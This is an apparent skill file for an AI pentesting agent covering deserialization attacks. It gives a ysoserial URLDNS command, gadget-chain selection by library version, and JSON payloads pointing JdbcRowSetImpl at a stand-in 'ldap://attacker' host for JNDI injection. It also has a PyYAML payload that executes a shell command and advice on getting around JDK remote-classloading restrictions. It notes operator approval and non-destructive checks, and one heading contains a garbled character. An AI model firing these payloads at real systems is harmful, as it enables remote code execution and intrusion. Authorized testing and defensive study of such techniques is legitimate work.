---
name: deserialization-attacks
description: Java gadget chain exploitation and polymorphic JSON/YAML typing confusion. Covers ysoserial gadget triage, Jackson enableDefaultTyping, PyYAML unsafe loading, and safe URLDNS out-of-band oracle confirmation.
metadata:
    origin: builtin
    source: persona/v0.1/skills/deserialization-attacks/SKILL.md
    tools: python3, curl
    triggers: ysoserial, gadget chain, jackson polymorphic, urldns oracle, java gadget, yaml.load, viewstate, readobject
    version: 3.1.0
---
Advanced deserialization targets polymorphic type resolvers and Java gadget chains where
the receiving parser reconstructs objects according to embedded class names and reflection.

1. SAFE OAST ORACLE CONFIRMATION (STEP 0 — URLDNS):
   Before firing command execution gadgets, confirm the Java deserialization sink non-destructively:
   - Generate URLDNS payload (invokes java.net.URL.hashCode() triggering DNS lookup, ZERO command execution):
     java -jar ysoserial.jar URLDNS "http://UNIQUE.interactsh-domain.com" | base64 -w0
   - Inject into suspect parameter, cookie (rememberMe), or HTTP header.
   - Observe DNS interaction on interactsh:
     If DNS request arrives, `ObjectInputStream.readObject()` is confirmed active!

2. JAVA CLASSPATH FINGERPRINTING & GADGET SELECTION:
   Select gadget chains based on fingerprinted dependency versions:
   - Apache Commons Collections:
     CC 3.1 - 3.2.1: CommonsCollections1 (InvokerTransformer, requires security manager bypass)
     CC 4.0: CommonsCollections2, CommonsCollections4
     CC 3.2.2+: CommonsCollections5, CommonsCollections6 (LazyMap via TiedMapEntry)
   - Spring Framework: Spring1, Spring2
   - Groovy: Groovy1 (MethodClosure invocation)
   - ROME / AspectJ / C3P0 for JNDI reference injection.

3. POLYMORPHIC JSON TYPING CONFUSION (JACKSON / FASTJSON):
   When Jackson `enableDefaultTyping()` or `@JsonTypeInfo(use = Id.CLASS)` is configured:
   Probe for SSRF / JNDI injection via arbitrary class instantiation:
     ["com.sun.rowset.JdbcRowSetImpl", {"dataSourceName":"ldap://attacker/o","autoCommit":true}]
   Fastjson AutoType Bypass:
     When AutoType is enabled or bypassed via class name formatting:
     `{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://attacker/o","autoCommit":true}`

4. PY签YAML & RUBY MARSHAL CONFUSION:
   - PyYAML `yaml.load(input)` without SafeLoader:
     `!!python/object/apply:subprocess.check_output [["id"]]`
   - Ruby `Marshal.load(input)`:
     Craft Gem::Requirement / Gem::SpecFetcher gadget chains to achieve code execution.

5. EVIDENCE & SITUATION HANDLING:
   - In Java environments with modern JDK (JDK 8u191+):
     Remote classloading over LDAP/RMI is blocked by `trustURLCodebase=false`.
     Pivot to local gadget chains (Tomcat BeanFactory, Groovy) instead of remote classloading.
   - Document exact library versions, vulnerable class name, and verification DNS interaction.

## Working method

- Confirm every sink with a non-destructive OAST callback before firing exec gadgets.
- Fingerprint language runtime and library versions before chain selection — wrong chain = noise.
- Prefer impact-bounded commands (id, hostname) over destructive payloads on production-like targets.
- Never hardcode RCE commands in generated payloads without explicit operator approval.
- Look for magic bytes in cookies, API parameters, uploads and WebSocket frames (`rO0`, `ac ed 00 05`, `O:`, pickle); in white-box work grep the source and strings.
- Cover PHP POP chains and .NET BinaryFormatter too; take versions from `pom.xml`, `requirements.txt` or stack traces and match gadget chains (CC1-7, Spring1/2, Groovy1, Laravel/RCE9).
- Report the sink function, class name, data flow, injection point, gadget chain and impact class.

## Sources

- https://github.com/frohoff/ysoserial
- https://portswigger.net/web-security/deserialization/exploiting
